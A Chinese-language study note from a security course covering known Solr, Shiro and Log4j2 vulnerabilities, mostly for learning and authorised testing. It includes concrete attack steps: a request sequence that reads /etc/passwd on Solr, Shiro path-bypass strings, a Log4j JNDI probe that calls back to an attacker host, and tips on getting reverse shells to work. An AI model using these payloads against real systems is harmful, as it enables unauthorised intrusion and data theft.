---
tags: [安全, 服务, 待核对]
---

# Solr、Shiro 与 Log4j 组件漏洞

Solr、Shiro 与 Log4j 组件漏洞，指 Java 服务端三个常用第三方组件——Solr 全文检索、Shiro 身份验证、Log4j2 日志——因管理端默认免鉴权、鉴权路径判断不严、日志值被当作表达式解析而产生的未授权与注入类 CVE。

## 组件风险来自「引了谁就承接谁的问题」

Java 开发习惯为每件小事引专业库，业务代码没写错，依赖带进来的解析器成了入口。所以测试起点是先确认组件与版本，再对照公开 CVE，并看代码有没有调用那个入口，见 [[第三方组件依赖挖掘]]、[[SCA 组件依赖分析]]。读历史漏洞列表的规矩是先看时间、再看有无 POC：没有 POC 的条目，知道有洞也用不了。

## Solr 的洞多数卡在 Admin 未鉴权

Solr 是基于 [HTTP](https://www.rfc-editor.org/rfc/rfc9110) 与 Apache Lucene 的全文搜索服务器，默认监听 8983，管理调试在 Admin 界面。识别靠图标（大版本样式不同，可反推版本）、端口 8983、页面标题与 Java 特征；端口可能被别的服务占用，只算「半强」特征，见 [[Web指纹识别]]。

- CVE-2019-17558，影响 5.0.0–8.3.1：落点是 Admin 配置项编辑，前提是未开鉴权（默认安装即免登录）；公开 EXP 传目标地址与命令，回显出 `id` 即成功。
- CVE-2019-0193，影响 8.2.0 以下：要 `DataImportHandler` 启用（默认不启用）且 Admin 未鉴权；满足后在 Dataimport 的 debug 模式提交 `<dataConfig>`，`dataSource` 写 `type="URLDataSource"`，`entity` 的 `transformer` 指向 script，脚本内调 `java.lang.Runtime.getRuntime().exec` 即执行。
- CVE-2021-27905，官方不修：先请求 `http://<靶机>:8983/solr/admin/cores?indexInfo=false&wt=json` 拿 core 名；再向 `/solr/<core>/config` POST `set-property`，把 `requestDispatcher.requestParsers.enableRemoteStreaming` 置 `true`；最后访问 `/solr/<core>/debug/dump?param=ContentStreams&stream.url=file:///etc/passwd` 读文件，本质是文件读取加 SSRF。

## Shiro 的漏洞面以鉴权绕过为主

Shiro 是 Java 的身份验证与授权框架，管认证、授权、会话与加密。典型结构是 `/login` 配 `anon`（免验证）、受保护路径配 `authc`（需验证），两条规则写在过滤器链里，见 [[身份验证与鉴权逻辑]]。黑盒特征最强：Cookie 里有 `rememberMe`，但这只证明用了 Shiro，能不能打还看版本与 key。

- Shiro-550 / Shiro-721，影响 1.2.4 及以下：`rememberMe` 值被反序列化，key 硬编码在 jar 包里，工具流程是检测框架、爆 key、挑链；有 key 也可能无链，链依赖目标 classpath 的实际依赖，见 [[Shiro 反序列化利用链]]。
- CVE-2020-11989，影响 1.7.1 以下：受保护路径后加 `%20`，`/admin%20` 直接进后台；升到 1.7.1 失效。
- CVE-2020-1957，影响 1.5.3 以下：受保护目录前插 `/xxx/..;/admin/` 这类分号路径，利用容器与 Shiro 路径解析不一致。
- CVE-2022-32532，影响 1.9.1 以下：`/permit/a%0any` 一类依赖正则写法的绕过，条件苛刻，教材判为风险较低。

## Log4j2 要版本、写法、可控变量三者齐备

Log4j2 是 Java 日志框架。当代码把用户可控值交给 `log.error` 打印、值里含 `${jndi:...}` 时触发 JNDI 远程加载，即 CVE-2021-44228，影响 2.0–2.15.0-rc1。

- 版本：2.14.1 能打，换成 2.20 后同样载荷毫无反应。
- 写法：同一版本同一个值，`log.error` 触发、`log.info` 不触发。
- 可控：值写死就没有洞；靶场能打，是因为留了参数供输入。

黑盒几乎无特征，请求与响应都不留痕迹，只能盲打：凡是参数或进日志的字段，都把值换成 `${jndi:rmi://<回连地址>/<类名>}` 一类探测串，先看 dnslog 有无记录，有记录再谈后续；蓝队问的正是攻击流量特征。

## 打不动时按命令、回显、出网逐项排除

一次没结果，别急着判定没洞：

1. 命令是否通用——换成 Linux 与 Windows 都能跑的命令。
2. 是否无回显——执行了但结果不返回，要另找回显点。
3. 是否不出网——让命令访问自己的 dnslog 域名，有记录说明确实执行，只是外连受限。

载荷还受目标系统约束：教材在 Windows 上用 bash 写的反弹一直没回弹，换弹计算器即成功，说明执行点存在、只是载荷与系统不匹配；代码换到 Linux 就通了。回连失败再查编码是否完整、协议与目标 JDK 是否匹配，见 [[反弹Shell与正反向连接]]、[[不回显带外通信]]。

## 版本表之外还要看代码

共同逻辑：先按版本区间缩小范围，再确认代码有没有启用并调用那个关键入口。删掉鉴权配置、关掉 `DataImportHandler`、把打印换成 `log.info`，版本再老也没有洞。白盒看 `pom.xml` 与引用包版本，顺调用链找触发点；黑盒靠特征缩小候选，剩下靠试，思路同 [[JNDI 注入]]、[[越权与未授权访问]]。

来源：第 82 天讲义；第 82 天视频笔记。相关：[[Shiro 反序列化利用链]]、[[Log4j2 日志注入]]、[[JNDI 注入]]、[[Jenkins 与 Jetty 组件漏洞]]

[[安全|返回安全]]

![[安全概念索引#组件与版本管理|专题导航]]
